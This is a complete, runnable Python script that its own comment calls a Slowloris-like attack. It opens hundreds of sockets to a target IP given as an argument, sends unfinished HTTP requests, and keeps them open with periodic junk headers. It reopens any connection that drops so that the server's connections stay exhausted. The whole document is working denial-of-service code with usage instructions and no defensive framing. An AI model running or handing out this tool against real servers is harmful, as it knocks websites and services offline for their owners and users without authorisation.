#!/usr/bin/env python3
# Minimal Slowloris-like attack: opens many sockets and slowly sends header bytes.
# Usage: python3 slowloris.py <dst_ip> [port] [delay_seconds] [sockets]
import socket, time, sys

def slow_client(dst_ip, dst_port=80, delay=10.0, sockets=200):
    sockets_list = []
    for i in range(sockets):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((dst_ip, dst_port))
            # send initial request lines but not finish (so server keeps socket open)
            s.send(b"GET /?%d HTTP/1.1\r\n" % i)
            s.send(b"Host: " + dst_ip.encode() + b"\r\n")
            sockets_list.append(s)
        except Exception as e:
            # ignore connect failures
            pass
    try:
        while True:
            for s in list(sockets_list):
                try:
                    s.send(b"X-a: b\r\n")
                except Exception:
                    try:
                        s.close()
                    except:
                        pass
                    sockets_list.remove(s)
            time.sleep(delay)
            # refill sockets if some closed
            while len(sockets_list) < sockets:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    s.connect((dst_ip, dst_port))
                    s.send(b"GET /?r HTTP/1.1\r\nHost: " + dst_ip.encode() + b"\r\n")
                    sockets_list.append(s)
                except Exception:
                    break
    except KeyboardInterrupt:
        for s in sockets_list:
            try:
                s.close()
            except:
                pass

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("Usage: slowloris.py <dst_ip> [port] [delay_seconds] [sockets]")
        sys.exit(1)
    dst = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    delay = float(sys.argv[3]) if len(sys.argv) > 3 else 10.0
    sockets = int(sys.argv[4]) if len(sys.argv) > 4 else 200
    slow_client(dst, port, delay, sockets)
